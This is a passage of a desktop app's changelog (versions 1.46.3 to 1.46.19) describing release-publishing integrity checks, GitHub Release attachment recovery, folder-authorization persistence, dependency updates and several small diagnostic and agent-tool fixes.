  - the final read-only confirmation of #292 (exit 0 only with every expected file confirmed);
  - the rule for another platform's more complete `release.json` (KEPT REMOTE);
  - the normal publish flow and the #290 checks.

## 1.46.19 - Finish a pending GitHub Release attachment without overwriting what the Release already has

**Functional validation pending.** Implementation and review by reading only: no build, suite, ruler, upload or run of
the new script. Scenarios 33 to 37 of `.continue/20261207-p1-publish-impact-preview.md` are for the test batch.

1.46.18 (#291) kept the files of a pending attachment and printed `gh release upload <version> <files> --clobber --repo
<repo>`. Run days later, that would overwrite what another platform attached in between: a Linux publish of the same
version attaches a `release.json` that lists macOS and Linux, and a late macOS `--clobber` would replace it with the
macOS-only one.

- **A recovery that never overwrites: `scripts/attach-pending.mjs` (new).** `guarda_anexo_pendente` writes
  `pending.json` in the folder (version, repository, platform, and each file's name, size and sha256) and copies the
  script there. Run, the script:
  - checks the repository and the tag on GitHub, and never creates either;
  - sends a kept file only while it is still the recorded one;
  - uploads a name the Release lacks without `--clobber`;
  - skips a name with the same content: size, then GitHub's sha256 `digest`, else a download hashed locally;
  - leaves other content, or content it cannot compare, on the Release, and reports the file as pending. This includes
    `release.json`: a later same-version manifest that lists macOS and Linux is never replaced by a late macOS
    recovery, and the report says whether it already lists the folder's files;
  - after a failed upload, reads the Release again and compares, since another process may have attached the name
    in between.

  It exits 0, and suggests removing the folder, only when a final read-only listing confirms every file of
  `pending.json` on the Release: name, upload state `uploaded`, recorded size and recorded sha256 (GitHub's `digest`,
  else a download hashed on disk). This applies to files it attached and files already there, so a file replaced by
  another of the same size, one that disappeared, or a half-uploaded one is named with the reason. A failed final
  listing exits 3 even when every file was already there. Otherwise it exits 3 and keeps the folder. It can be run
  again, and it never builds, sends to the server, creates a tag or Release, deletes an asset, or deletes the folder.
- **`guarda_anexo_pendente`** now records the folder (`attach-pending.mjs --record`) and prints `node
  <folder>/attach-pending.mjs`, quoted for the shell, instead of the `--clobber` command. If the record cannot be
  written, it says so and tells the operator to attach by hand without `--clobber`.
- **Unchanged:** the normal publish flow and its first attachment attempt (`anexa_na_release_do_github`, with
  `--clobber`, as `prova:anexa` measures), the keeping of the files, the #290 checks and partial publishes.

## 1.46.18 - Keep the files of a GitHub Release attachment that did not happen, and print the exact command to finish it later

**Functional validation pending.** Implementation and review by reading only: no build, suite, ruler or publish was
run. Scenarios 28 to 32 of `.continue/20261207-p1-publish-impact-preview.md` are for the test batch.

When the server publish succeeded but the attachment to the GitHub Release did not (no `gh`, no Release yet, or a
failed upload), the run printed a `gh release upload` command naming the checked copies in
`src-tauri/target/publish-stage` by relative, unquoted paths, and then removed that folder. The command pointed at
nothing, and finishing the attachment meant another build or another `scp`.

- **The verdict is used.** The main flow reads the verdict of `anexa_na_release_do_github` (it went to `/dev/null`).
  - **Attached:** `publish-stage` is released, as before.
  - **Anything else:** the new `guarda_anexo_pendente` moves `publish-stage` to
    `src-tauri/target/release-attach-pending/<version>-<run id>/` and copies the pacman database files there.
- **The kept files are safe from later runs.** Nothing else writes in that folder: `--stage-publish` empties only
  `publish-stage`, a build removes only `bundle` folders, and every run has its own id. A later publish neither removes
  nor replaces them.
- **What it prints.** The server publish is complete; only the attachment is pending, and why. Then the folder, and the
  command `gh release upload <version> <files> --clobber --repo <owner/repo>`:
  - the paths are absolute and quoted with `printf %q`;
  - `--repo` comes from `origin`;
  - it works from any directory, with spaces in the paths, and does nothing but the attachment.

  The notice is repeated after the timing table.
- **`anexa_na_release_do_github`** keeps its verdicts and calls (`npm run prova:anexa`). It no longer prints its own
  hand command, which named the files before they moved.
- **Failures here are reported and never abort.** Every step of the new function is a tested condition under
  `set -euo pipefail`. If the folder cannot be kept, the run says where the files still are and that the next publish
  empties that place.
- **Unchanged:** the 1.46.17 integrity checks, partial publishes, the exit status (0 once the server publish succeeded),
  and the server and GitHub Release uploads themselves.

## 1.46.17 - Refuse a publish whose release.json cannot be proved to be this run's manifest, or whose files do not match it, before anything is sent

**Functional validation pending.** Implementation and static review only: no suite, ruler, simulator, installer build
or publish was run. Scenarios 16 to 27 of `.continue/20261207-p1-publish-impact-preview.md` are for the test batch.

**Policy change, decided by the owner on 07/12/2026:** a publish is blocked when it cannot be proved that `release.json`
belongs to this run's generation and matches the files that go up. A partial publish with a valid manifest is still
allowed, and the loss of a platform stays information. Recovering the Linux distribution is not part of this change.

The 1.46.15 preview already said when no candidate of this run existed, but the upload went on. `publish_release`
sent the files release.json listed, found by name in the bundle, as they were. After a failed generation, a same-version
retry uploaded the current bundle next to the published manifest's sha256 and signatures.

- **First thing in `publish_release`: `publish-impact.mjs --check-publish`.** It runs `checkCandidate` with the
  receipt, the same rules as the preview, with two more on the receipt: a non-empty list of distinct file names, and
  this machine's platform. It refuses all of these:
  - a generator that exited non-zero or found no artifact;
  - a missing, invalid or older receipt (another run's id);
  - a leftover `release.json`, or one changed after the generation (sha256);
  - another version than `version.md`'s;
  - a manifest without this platform's artifacts or with incomplete entries.

  It runs before the Mac slice, anna, Apple-signature and key checks.
- **Right before the `scp`: `--stage-publish src-tauri/target/publish-stage`.**
  - Every artifact `release.json` lists for this platform must be in the bundle exactly once, with the declared size
    and sha256, and with its `.sha256` file stating the same.
  - It is copied into the stage directory and hashed again, and `release.json` is written there from the checked bytes.
  - The `scp` sends those copies and the GitHub Release receives them, so the checked files are the uploaded ones.
  - A missing file, a size or checksum mismatch, a file found twice, or a local file other than the declared one is
    refused here.
- **A refusal** prints `PUBLISH REFUSED`, the reason, what to do (publish again so the manifest is regenerated, or
  rebuild with `--force`) and «Nothing was sent». `publish_release` returns before the `scp`, so the GitHub Release step
  never runs.
- **Not waivable.** `SHVIA_PUBLISH_SEM_MESCLAR=1` still only replaces the published manifest instead of merging.
- **Independent of the preview.** The preview reads the published copy and never blocks. A failure of that copy does
  not touch the check, which never reads it. Its wording now says the integrity check runs before the upload.
- **Unchanged:**
  - local builds without `--publish`;
  - the reuse path, which regenerates `release.json` in the same run;
  - the same-version merge: other platforms' entries are checked for completeness only;
  - the signature, notarization, key and post-upload URL checks;
  - the pacman database files, which are not in the manifest and go up as before;
  - a same-platform entry kept from another machine must still be in this bundle, as before, and now with the
    declared bytes.

## 1.46.16 - Code mode's authorized folders and project bindings are saved for real: a failed write is reported, and a damaged list no longer brings back the old bindings

**Functional validation pending.** This round is implementation and static review only: no suite, simulator, app build
or install was run, and no real authorization file was read or changed. The new module and `cerca.rs` passed Clippy
(`-D warnings`) in an isolated crate with a stub window, for Linux, macOS and Windows. The test batch's scenarios are in
`.continue/20261207-f07-folder-grant-persistence.md`. F07/D22 of shvia-web's ecosystem plan. F07's overall acceptance
stays open.

Until now `pastas-autorizadas.json` and `modo-code-bindings.json` were written with `std::fs::write` and the result was
dropped. So `pickFolder` and `setBinding` could answer success with nothing saved. Any list that could not be read
(missing, blank, malformed or unreadable) went down ADR-031's one-time legacy migration and was rewritten from the
bindings. A damaged list therefore brought back every folder the bindings named, and nothing kept a copy of it.

- **`code_bridge/cerca/persistencia.rs` (new), with no window, so the batch can drive it in a temporary folder.**
  - **Six read outcomes:** missing, blank, valid, malformed, permission denied and other read error. Only a valid list
    authorizes anything; a missing one is empty, or the legacy seed under the next rule.
  - **The migration needs evidence.** It runs only when the list is missing (not blank, malformed or unreadable), the
    bindings parse, and the new marker `pastas-autorizadas.migrada` is absent. The marker is written with the first list,
    and on the first valid read of a list from an earlier version. A list removed or damaged later never reopens the
    migration.
  - **Writes replace the whole file:** a hidden temporary in the same folder, flushed, closed, then renamed over the target.
    On Unix the folder is flushed too. On failure the temporary is removed and the target is untouched. A read-only
    target is refused; a symbolic link is written through as before; on Unix the permission bits are kept.
  - **One lock** for every read-modify-write of both files: two windows authorizing at once both land (the app is
    single-instance).
  - **Nothing unreadable is written over.** An unreadable file stops the change. A malformed one is copied to
    `<name>.unreadable-<seconds>` before a write the person asked for starts it over, with only the new entry.
  - **A retry adds nothing twice:** a folder already listed, as written or by its real path, is not added again.
- **The bridge answers what happened (`cerca.rs`, `dialogos.rs`, `code_bridge.rs`, `sessao.rs`).**
  - `pickFolder` resolves with the folder only once it is in the list on disk. Otherwise it rejects with
    `{error, codigo}`: `autorizacoes_sem_permissao`, `autorizacoes_ilegiveis`, `autorizacoes_sem_permissao_de_gravacao`,
    `autorizacoes_nao_gravadas` or `pasta_inacessivel`. A cancel still resolves `{path: null}`, now with `canceled: true`.
  - `setBinding` is `ok` only once the binding is on disk. A request without a project is refused (`projeto_invalido`)
    instead of being answered `ok`. `getBinding` answers a broken file with its failure (`vinculos_*`), not as
    "no binding".
  - The four panel actions and `spawn` refuse when the list cannot be read. A blank or malformed list keeps
    `codigo: pasta_nao_autorizada` and adds `motivo` (`autorizacoes_vazias` / `autorizacoes_corrompidas`), so the page's
    «Autorizar esta pasta» starts the list over. An unreadable list has its own `codigo`. The list is read before the
    target path is resolved, so a broken list gives every path the same answer.
  - Sentences for the person, in Portuguese like the bridge's other errors, with no path and no OS error text.
- **Docs:** ADR-031 "Persistence", the module and local-persistence rows in `docs/arquitetura.md`, the fence entry in
  `docs/funcionalidades.md`, and the reply contract in the shim's comments.
- **Unchanged:** the dialog is still the only way to authorize a folder. The comparison is still of canonical paths, per
  component. The two file formats are the ones every earlier version reads. The scope is still this device: ownership
  across accounts belongs to F02. `ultimas-pastas.json` (where the dialogs open) keeps its best-effort write: it
  authorizes nothing.
- **For shvia-web (recorded separately, not done here):** `pickFolder()` in `code-mode.js` catches every rejection as a
  cancel. A failed authorization therefore still shows nothing. The page should show the reply's sentence and map the
  new codes.

## 1.46.15 - Compare only a manifest this run generated: say the impact could not be determined when the generator failed, found nothing, or left an invalid release.json

**Functional validation pending.** Implementation and static review only, as for 1.46.14: no suite, ruler, simulator,
installer build or publish was run. Scenarios 8 to 15 of `.continue/20261207-p1-publish-impact-preview.md` are for
the test batch.

1.46.14 (#287) compared the published manifest with `release.json` as it found it. When `release-manifest.mjs` fails,
or finds no artifact and exits 0 without writing, the build goes on and `release.json` still holds the published copy
the merge downloaded, or a leftover of an earlier build. The preview then compared the published manifest with itself
and said every platform was preserved and none lost an update.

- **A receipt for each generation.** `release-manifest.mjs` removes `src-tauri/target/release-manifest.receipt.json`
  first thing and writes it last, with the run's id (`SHVIA_MANIFEST_RUN_ID`, which `build-local.sh` sets for each
  run), a status (`ok`, or `no-artifacts` when it writes no manifest), the version, the platform, this build's files,
  and the sha256 of the exact bytes it wrote to `release.json`. A receipt that cannot be written is a warning, and the
  manifest is not affected.
- **Only that candidate is compared.** `publish-impact.mjs` accepts `release.json` when all of these hold:
  - the generator exited 0;
  - the receipt carries this run's id;
  - the sha256 of `release.json` is the receipt's;
  - it is valid JSON, with a semver version and a platforms object;
  - its version is the one in `version.md`;
  - this platform has artifacts, and they include every file of this build;
  - every artifact has file, size and sha256.

  The exit code and the file's date are never the only test. Otherwise it prints that the impact could NOT be
  determined, and why: the generator failed or did not finish, it found no artifact, the file is not the one generated,
  or it is invalid or incomplete. It prints no comparison and no «No platform loses» line.
- **The published copy cannot stop a publish.** Its directory, the copy and a byte-for-byte check are tested
  conditions in `guarda_copia_do_publicado`, so a failure leaves the published side «not read» and the publish goes on
  under `set -euo pipefail`. Under `SHVIA_PUBLISH_SEM_MESCLAR=1` a missing temporary file now skips the read for the
  preview instead of ending the publish. A copy that is not a manifest (no semver version or no platforms) is
  treated as not read.
- **Labels.** The header names the two sides: «published before this publish» and «candidate generated by this run».
  A platform whose candidate is older than today's offer is labelled «OLDER (downgrade)» (from the review of #287,
  e88f8cf).
- **Unchanged:** the publish policy (a partial or a failed generation is still uploaded as before; see the record's
  pre-existing risk), the abort on a failed read of the published manifest, `release.json` and its merge rule,
  signatures, checksums, the reuse path and `build-local.ps1`.

## 1.46.14 - Show, before any upload, what a publish does to each platform's updates, and stop promising a merge when a new version starts the manifest over

**Functional validation pending.** This round is implementation and static review only: no suite, ruler, simulator,
installer build or publish was run. The scenarios for the test batch are in
`.continue/20261207-p1-publish-impact-preview.md`.

The Mac publish of 1.46.7 (05/12/2026) replaced a 1.46.2 manifest that had macOS and Linux with one that has macOS
alone, because `release-manifest.mjs` starts the manifest over on a new version. From then on the server answered `204`
to every Linux install, including those below 1.46.2, which had been offered 1.46.2. The publish log said «o manifesto
novo mescla em cima disto». This is a preventive step for the queue card P1 «publicar-linux»: it does not bring Linux
back, which still depends on the owner's publish decision.

- **The impact, before any upload.** `scripts/publish-impact.mjs` (new) compares the manifest published before this
  publish with the `release.json` about to go up. `build-local.sh --publish` runs it between the manifest and the
  upload (`publish_impact_preview`).
  - For each platform it prints the version offered today and after the upload, and whether the platform is added,
    updated, preserved, removed or was already absent. A platform with several formats gets one
    more line with every format's before and after, separated by « · »: Linux `AppImage`, `deb` and `rpm`; Windows
    `setup.exe` and `msi`.
  - Every update offered today that would not be offered after is listed with 🔴: a platform removed, a format removed,
    or an older version. A platform that was already absent is said not to be a loss.
  - It follows the server's rule (shvia-web `app/Http/Controllers/Api/DesktopUpdateController.php`): the platform's
    `version` when the entry has one, else the manifest's; the suffix each channel is served; an artifact without
    `signature` does not count.
- **The published manifest is kept for the comparison.** `fetch_remote_manifest` copies it to
  `src-tauri/target/release.published.json` before the merge overwrites `release.json`. With nothing published (`404`)
  the preview treats every platform as new. With `SHVIA_PUBLISH_SEM_MESCLAR=1` the manifest is still downloaded, for the
  preview only, and the preview says it is replaced, not merged. If it cannot be read, the preview says the impact on
  the other platforms is unknown.
- **Messages that promised a merge.**
  - The line after the download now says whether this build is the same version (merged, the others kept) or a new
    one (started over, nothing of the published version kept).
  - `release-manifest.mjs` names the platforms it drops when it starts over.
  - The comments in `build-local.sh`, `docs/build.md` and `docs/arquitetura.md` that called the manifest merged without
    the version condition now state it.
- **Unchanged:**
  - the publish policy: nothing is blocked or asked, and refusing a partial publish is a separate decision;
  - a failed read of the published manifest still aborts the publish before the preview (1.6.20);
  - `release.json`: its format, signatures and checksums, and the merge rule (same version merges by file, a new
    version starts over). Nothing of two versions is mixed under one;
  - `build-local.ps1`, which builds the Windows manifest and does not publish.

## 1.46.13 - Land the dependency updates Dependabot proposed on 07/12/2026, except `rustls` 0.23.48 and Tauri's npm packages

Dependabot opened four PRs on 07/12/2026. Their changes land here as one versioned commit, never as a merge of the PRs (the
rule from 1.6.35, `docs/build.md`, "Dependabot"): two whole, two in part. All four were cut from master 1.46.11, and no
two touch the same file.

- **`@anthropic-ai/claude-agent-sdk` 0.3.336 in the Claude runner (#279).** Its changelog (0.3.333 to 0.3.336) has one
  breaking change, in 0.3.333, and it does not reach the runner. The `mcpServersDelivery` default became `initialize`,
  which matters only to a host that passes `mcpServers` to a Claude Code older than 2.1.326. The runner passes no
  `mcpServers` and starts the Claude Code the SDK bundles (parity 2.1.336). The other changes are additions, or touch
  fields the runner does not read: Agent and Read `tool_use_result`, `startup_failure_reason`, the `Interrupt` hook. The
  runner's translator keeps only the `init` system message and the `result`. Measured with 0.3.336 installed:
  `prova:cd` (the real runner and SDK against a local stand-in for the API), `prova:politica` (152 passed),
  `prova:runner` and `prova:runner-version`.
  - The runner's lockfile comes from the PR's branch, whose own `version` had stayed at 1.45.5.
    `scripts/sync-version.mjs` does not carry `claude-runner/package-lock.json`, so this commit sets it to 1.46.13 by hand.
- **`actions/setup-node` 7.2.0 and `actions/download-artifact` 8.0.2 (#280)**, the pinned SHAs in `ci.yml`,
  `plataformas.yml`, `windows-installer.yml` and `windows-updater-rehearsal.yml`.
- **`sha2` 0.11.3 in the app (part of #282)**, in `src-tauri/Cargo.lock` only.
- **`vite` 8.4.1 at the root (part of #281).** The range in `package.json` and the lock. `rolldown` 1.3.4 and `postcss`
  8.5.34, which vite 8.4.1 asks for, were already in the lock. `npm run build`, `prova:bump` and `prova:dependabot` pass.
- **Not landed: `rustls` 0.23.48 (the rest of #282).** It deprecates `rustls::crypto::ring::default_provider()`
  ("no support for post-quantum algorithms"). The app installs that provider in four places:
  - `code_bridge/assinatura/servidor.rs`;
  - `code_bridge/pentest/engine.rs`;
  - `code_bridge/pentest/sync.rs`;
  - `code_bridge/resume_owner.rs`.
  With `-D warnings`, Clippy failed on #282 on macOS, Windows cross-compiled and Windows MSVC. Moving on needs a choice:
  another provider (`aws-lc-rs`, with its build tools on Windows), or keeping `ring` knowingly. `rustls` stays at 0.23.46.
- **Not landed: `@tauri-apps/api` 2.13.0 and `@tauri-apps/cli` 2.13.0 (the rest of #281).** They go with the `tauri` crate,
  the same minor (1.12.2, 1.43.2). The app still resolves `tauri` 2.12.7. `tauri` 2.13.0 is on crates.io since
  28/11/2026, but Dependabot's cargo group did not propose it. Its WebView crates move by hand, with tauri and wry
  (`.github/dependabot.yml`).
- #281 and #282 stay open for what they still propose.

## 1.46.12 - `serde_json` 1.0.157 in the app and the capture sidecar, for RUSTSEC-2026-0649 and RUSTSEC-2026-0650

Two RustSec advisories against `serde_json` 1.0.154 were published on 06/12/2026, and the `cargo deny` step of the
"Provas" job failed on master's lockfile because of them, on every PR (Dependabot's #279 was the first to show it). Both are fixed in
1.0.157, out on 07/12/2026.

- **RUSTSEC-2026-0649:** deserializing a `RawValue` from a `Map` skipped JSON validation.
- **RUSTSEC-2026-0650:** parsing a `Value` from untrusted input could overflow the stack.
- `cargo update -p serde_json --precise 1.0.157` in `src-tauri/Cargo.lock` and `src-tauri/traffic-capture/Cargo.lock`,
  the two manifests `ci.yml` runs `cargo deny` on. No other dependency moved in either lockfile.
- `cargo deny check advisories` passes locally on both after the update.
- The yanked-crate lines in the same output (`pin-project-lite` and others under `zbus`) are warnings, not the failure, and
  are left for the next dependency round.

## 1.46.11 - A files.pick that runs out while the chosen files are prepared answers only `expirou`, and nothing of the selection reaches the page

Asked on 05/12/2026 (queue item J5). The agent's `files.pick` checked its deadline once, when the person confirmed the
picker. After that the desktop read and encoded up to 30 files of up to 10 MB and replied with all of them, however long
that took. A choice made in time could reach the page after the agent had stopped waiting.

- `preparar_selecao` (`code_bridge/dialogos.rs`) checks the request's deadline (`inicio + teto`, from `aparelho.rs`):
  - before each file's read starts;
  - once more after the last file.
- The callback serializes the reply and checks the deadline one last time, right before handing it to the page.
  `code_bridge::reply` was split into `resposta_js` and `enviar_resposta` for that; every other caller still uses
  `reply`.
- Past it, the rest of the selection is not read, the files already prepared are dropped, and the reply is a single
  `expirou` with only `erro` and `codigo`: no name, size, content or `skipped` line.
- The sentence is true for the moment the deadline was found past: nothing read, reading interrupted and the part read
  discarded, or everything read and discarded. Each one says that nothing was sent.
- The picker's last folder is remembered only for a selection that was sent.
- This follows the late-discard rule the screen capture already had.
- **Unchanged:**
  - the person's cancel;
  - the 10 MB and 30-file limits;
  - the chat's own attachment picker (`pickFiles`, the same picker with no deadline).
- Docs: ADR-039 in `docs/decisoes.md`, and the device commands paragraph in `docs/funcionalidades.md`. Activity record:
  `.continue/20261205-j5-prazo-selecao-arquivos.md`.
- **Functional validation pending.** Nothing was run in this round: no test, no simulator, no app. The four scenarios
  and the attachment regression are listed in the activity record for the test batch.

## 1.46.10 - A Codex check the npm registry did not answer is recorded as such, not as up to date

The queue's N5 still has to see the Codex notice on the MacBook. Following what `ultimaNoNpm()` returns, through
`atualizarCodex()` (`codex-runner/atualizar.mjs`) to the app's record (`src-tauri/src/code_bridge/codex_em_dia.rs`), showed
that an npm registry that gave no version made the runner answer `em_dia`, the same line as a confirmed current version,
and the record kept only the date. "Could not check" and "Codex is current" could not be told apart without running the
pass again.

- **The runner (1.8.1)** answers `{"resultado":"consulta_indisponivel","atual":…,"metodo":…}` when the registry gives no
  valid version (`versaoValida`, `^\d+\.\d+\.\d+$`). Nothing is installed and nothing is told. `em_dia` on the npm path
  now always carries `ultima`. The Homebrew path is unchanged: Homebrew decides and the registry is not asked.
- **The app** reads an `em_dia` without `ultima` for an npm or unmanaged install, which is how a runner before 1.8.1 said
  the same thing, as `consulta_indisponivel`. The result gives no notification, and the notices already given are kept.
- **`codex-atualizacao.json`** keeps the last pass in `ultima_tentativa`: `resultado`, `em` (the attempt, in Unix seconds),
  `metodo`, and `instalada`, `consultada` and `obtida` only when known. Only structured fields: a result the app does not
  know is stored as `resposta_invalida`, an unreadable answer as `sem_resposta`, a version only if it reads as one, and the
  reason a package manager printed stays in the notification. A record written before 1.46.9 has only `verificado_em`:
  it still sets the 20-hour cadence and reads as no known result, never as up to date.
- `motores::versao_limpa` is shared with the record. Docs: ADR-051 amendment, `docs/funcionalidades.md`,
  `codex-runner/README.md`. The request, the change and an example record are in
  `.continue/20261205-n5-codex-update-result.md`.

Functional validation pending: nothing was tested or run against npm, Codex, the app or a notification. `cargo clippy
--all-targets` is clean. `codex-runner/atualizar.test.mjs:88` still expects `em_dia` from a registry that gave nothing,
and is adjusted in this pull request during the batch. The pull request lists the four scenarios to check.

## 1.46.9 - The macOS Diagnostics panel says where a shvia:// link would go: this installation, another one, or none

Queue item J5 (checks that only run with the app open) includes the `shvia://` links of ADR-038. With two copies of ShvIA
on a Mac, both carry the same identifier and both declare the scheme, so a link can land in the copy the person is not
using, and nothing on screen says so.

- **A new line, «Destino dos links shvia://», macOS only** (`src-tauri/src/diagnostico/links.rs`).
  - It asks Launch Services which app it would pick, through `NSWorkspace`'s read API
    (`URLForApplicationToOpenURL:`), without opening the URL or changing the default application.
  - It compares that bundle's canonical path with this process's bundle. The identifier only says whether the other
    bundle is ShvIA.
  - It shows the target's `CFBundleShortVersionString` when there is one.
- **The cases:**
  - «esta instalação»;
  - «outra instalação do ShvIA»;
  - «outra instalação: outro aplicativo»;
  - «nenhum aplicativo registrado»;
  - «não foi possível determinar», which also covers a copy running from App Translocation;
  - a development build, which runs from no `.app`, so its identity cannot be confirmed. Its line names what macOS
    would open instead.
- **The copyable report carries the same line, with no personal path.** Locations are named by kind: `/Applications`,
  `~/Applications`, a mounted volume, a user folder, a temporary macOS location, another folder.
- **The decision is plain Rust, compiled on every platform,** so it can be tested anywhere. Only the reading is macOS
  code. The Linux and Windows panels, the scheme registration, the single-instance hand-off and the global shortcut are
  unchanged. No new crate: `objc2` 0.6 and `objc2-foundation` 0.3 were already macOS dependencies.

Functional validation pending. The pure part was compiled alone with `-D warnings`, and the macOS reader is first compiled
by CI's macOS job. No test was written or run, and no link was opened. The record, with the four cases to check and the
link rehearsal from ADR-038, is `.continue/20261205-j5-macos-link-handler.md`.

## 1.46.8 - Say before a build which anna a new package would take from this terminal, and whether it would pass

Queue item N13. Which anna the staging packages depends on the shell that runs the build. On samirb3, 05/12/2026,
`/usr/bin/anna` was 0.11.15 and `~/.local/bin/anna` 0.16.8. A terminal with `~/.local/bin` first takes 0.16.8; a shell
with only the system PATH, which a non-interactive `ssh host cmd` can be, takes 0.11.15, below the floor. The staging
only said which one it took after the build had started.

**New: `node scripts/stage-anna.mjs --source-check`** (also `npm run anna:check`), read only.
- **Lookup:** the staging's own, `--from` (`./build-local.sh --anna`), then `SHVIA_ANNA_BIN`, then the first anna on
  PATH.
- **What it prints:**
  - how the anna was chosen, its path and its version;
  - the floor result (0.16.5);
  - the comparison with the latest shvia-code Release; a failed read or the `SHVIA_ANNA_ANTIGO_OK=1` waiver is said as
    such;
  - every other anna the terminal can see without choosing it, marked as on or not on this PATH;
  - a verdict for a local build and for a `--publish`.
- **Errors:** a named path that does not exist, or a binary that does not report its version, is an `ERROR` with
  exit `1`.
- **Exit codes:** `0` means a publish would take it; `3` means a build or a publish would refuse it, or none was found.
- **Scope:** it needs no bundle and no `rustc`, and it exits before anything is copied or removed. It describes the
  source of a new package; what an installer carries is read from that package.

**Unchanged:** staging, `--reuse-check`, reuse and publishing. The only move is that the lookup now runs before the
target triple. Docs: `docs/build.md` (*Before a build: which anna would a new package take?*). Record:
`.continue/20261205-n13-anna-source-check.md`.

**Functional validation pending.** No test, simulator or build was run, and no machine was changed. `node --check` passes
on the script. Numbered after 1.46.5 to 1.46.7 (#272, #273, #274), which landed first.

## 1.46.7 - Record which installers the 1.11.0, 1.12.0 and 1.12.1 Releases still carry on GitHub

Queue item J4 of the Desktop panel said the Releases 1.11.0 to 1.12.1 had no installer. A read-only inventory, made
on 2026-12-05, says otherwise:

- **1.11.0** has the full set the distribution planned at the time: the Linux `.AppImage`, `.deb`, `.rpm` and Arch
  package, and the Apple Silicon `.dmg` and `ShvIA.app.tar.gz`. Each has its `.sha256`, and `release.json` lists both
  platforms.
- **1.12.0** is a Release with no assets.
- **1.12.1** has the Apple Silicon set and its `release.json` (`macos` only). Linux is absent from a Release that has
  other packages.

Windows and Mac Intel were not expected then: there was no Windows publish until 1.44.1, and no universal Mac app
until 1.44.2. The record, with links, the repeatable read-only commands and the decisions it leaves to the owner, is
`.continue/20261205-j4-release-assets.md`, listed in `.continue/README.md`.

**Documentation only.** Nothing was downloaded, built, signed, tagged, attached or published. Checksums against the
binaries, installs and the updater flow are left for the test batch. 1.46.5 is taken by the open draft #272.

## 1.46.6 - The Claude account proposal opens with a decision brief: what already works, and what deleting the seed would change

Queue item M1 asks the owner whether to delete `contas_claude::semente()`, and the recorded choice was
"Quero ler antes". `.continue/contas-claude-macos.md` was written on 08–09/09/2026, before most of the
feature shipped, so reading it alone gave a wrong picture of what exists.

**What changes (`.continue/contas-claude-macos.md` only):** a short brief at the top, checked by reading
the code, not by running it. It covers:
- **The three original questions, as the code answers them today, each with the file and function that
  prove it:**
  - the variable per profile: `Var`, `do_json()`, `resolver()` and `aplicar()` in `contas_claude.rs`,
    plus the destination filter in `cli_config.rs`;
  - registration by alias from Settings: `descobrir()`, `candidatos_de()`, `registrar_por_alias()`, and
    the `claudeAccountsDetect`/`claudeAccountAdd` verbs;
  - a missing login told apart from an unknown state: `claude_auth_status()` and `proveniencia()` in
    `code_bridge/login.rs`.
- **A table of what the person sees today, and with the seed removed,** for five cases:
  - first install, with and without the legacy directories;
  - a valid registry with a selected account;
  - a registry that cannot be loaded, split between invalid JSON (moved aside, seed written) and no read
    permission (left alone, seed answered, every write refused).
- **When saved profiles stay available, and when someone has to register again.**
- **The decision still open, and a recommendation:** keep `semente()`, and correct the stale texts
  instead. The texts are the module header that says `aplicar()` knows one variable, and the SHVIA-WEB
  `claude_accounts_empty` copy that describes only the two folders.

**Unchanged:**
- `semente()` and every line of code;
- `.continue/estado-atual.md`;
- the historical proposal, kept below the brief;
- the document stays in `.continue/`, with no ADR number. The number the old text names, ADR-034, now
  belongs to the Run.

## 1.46.5 - The state note says what master holds, what each platform received, and when the installer carries Anna

The queue's N3 asked for the continuity note to be current. On 1º/12 it was brought to 1.45.6 and on 02/12 to 1.46.0,
and two gaps were still open on master at 1.46.4. The header stopped at 1.46.0, and the note told the next session that
Anna «viaja dentro do instalador desde a 0.18.0». The Mac 1.45.0 and 1.45.3 went out without it, and since 1.45.4 the
installer carries it only under conditions.

- **The header** covers 1.46.1 to 1.46.4 with what each left open, and says that its versions are master's (`version.md`)
  unless a line names a platform's package.
- **"Onde estamos", 05/12/2026:**
  - master against the published packages, from the GitHub Release asset lists: 1.46.0 to 1.46.2 carry the Mac and Linux
    files, 1.45.9, 1.46.3 and 1.46.4 carry none, and no Release after 1.44.1 has a Windows installer;
  - what Anna a package is known to carry, only where that package was inspected: the Mac 1.45.0 has none, and the Mac
    and Linux 1.45.7 carry 0.16.8;
  - what a real package still has to show.
- **The sentence about Anna in the installer is corrected under "Herança".** A few lines cover the default publish
  (requires the latest Anna and refuses its absence), `--publish --no-anna` (the deliberate way without it), and a local
  build with no binary (warns and ships without it). They also tell the bundled Anna, beside the app's executable, from
  one the app finds on the machine (PATH, `~/.local/bin`; on Windows `where`, then `%LOCALAPPDATA%\Programs\anna`), as
  Diagnostics does with «(do instalador)» and «(do sistema)». Details stay in `docs/build.md`. The Windows item's
  "since 0.18.0 anna travels in the installer" is corrected the same way.
- The dated historical notes and the macOS and Windows checks that still need a real run are unchanged.

Documentation only: nothing was built, published or tested. The checks for the default publish, `--no-anna` and a local
build with no binary are listed in the pull request for the next batch.

## 1.46.4 - browser.read keeps room for the page's main content when a long menu would fill its 150 elements

A portal with 180 links in its side menu and a «Baixar fatura» button in its content read only the first 150 menu
links: `browser.read` numbered the eligible controls in document order and stopped at 150. The button never reached
the agent, and neither did anything else in the content.

**What changes (`src-tauri/src/code_bridge/navegador.js`, `ler`):**
- **Everything fits:** the controls are still all of them, in the same order, with the same numbers.
- **The list is cut and the page names its main content (`<main>` or `role="main"`):** up to 100 places go to the
  controls inside that region, the first ones in document order. The first controls outside it fill the rest, at
  least 50 when both sides have more, so part of the navigation stays. A side with fewer than its share gives the
  remainder to the other. In the portal above: 140 menu links and the button.
- **No main region, or every control inside it:** the first 150, as before.
- **Order and duplicates:** the chosen list keeps document order. Every element is either inside the main region or
  outside it, so none appears twice. The selection depends only on the page's order, so it is deterministic.
- **Numbering:** elements are numbered after the final list is chosen, and the number is the key `descrever` and
  `agir` use. The ref returned for «Baixar fatura» is the button the consent dialog describes. A new reading still
  invalidates the old numbers, and a target that changed after the question is still refused.
- **`totalElementos`** still counts every eligible control before the cut.

**Unchanged:** the tool's answer format, `sanear_leitura` and its caps (150 elements, 20 000 characters of text, label
and link lengths), the text read, the labels, the consent dialogs and the Assumir/Devolver flow. No Rust code changed.
`docs/decisoes.md` (navegador-local) records the rule.

**Functional validation pending.** This round is implementation only: no test was written or run, and no real site
was opened. `node --check` passes on the script, and so does `npm run prova:bump`.

## 1.46.3 - Rehearse the Windows updater through the app, from the menu, against a test HTTPS server

Nobody had measured how a Windows install changes version through the app. `windows-installer.yml` runs the installer
by hand over the last published one; the app's own path (*Ajuda → Verificar atualizações…*, the server's answer, the
native question, the signature check, the installer the updater starts, the app coming back) had never run on Windows
against a server we control.

**New test infrastructure:**
- `.github/workflows/windows-updater-rehearsal.yml`, on a disposable `windows-latest` runner:
